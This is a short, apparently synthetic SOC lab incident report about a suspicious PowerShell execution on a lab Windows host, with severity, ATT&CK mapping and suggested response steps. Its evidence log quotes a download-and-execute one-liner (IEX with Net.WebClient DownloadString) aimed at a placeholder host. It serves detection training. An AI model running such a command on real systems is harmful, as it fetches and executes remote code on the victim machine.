# Incident 8: Suspicious PowerShell command

- Source: synthetic sample data
- Severity: high
- Host: SOCLAB-WIN
- MITRE ATT&CK: T1059.001
- Status: needs human review

## Summary

A suspicious PowerShell command was executed, attempting to download and execute malicious code from an invalid URL. This command is indicative of a potential attack.

## Suggested actions

isolate host, collect evidence, review logs, contact owner

## Warnings

- None

## Evidence

    evt-029 2026-01-05T15:00:00+00:00 event=1 {'image': 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', 'commandLine': "powershell.exe IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a')", 'user': 'LAB\\student'}
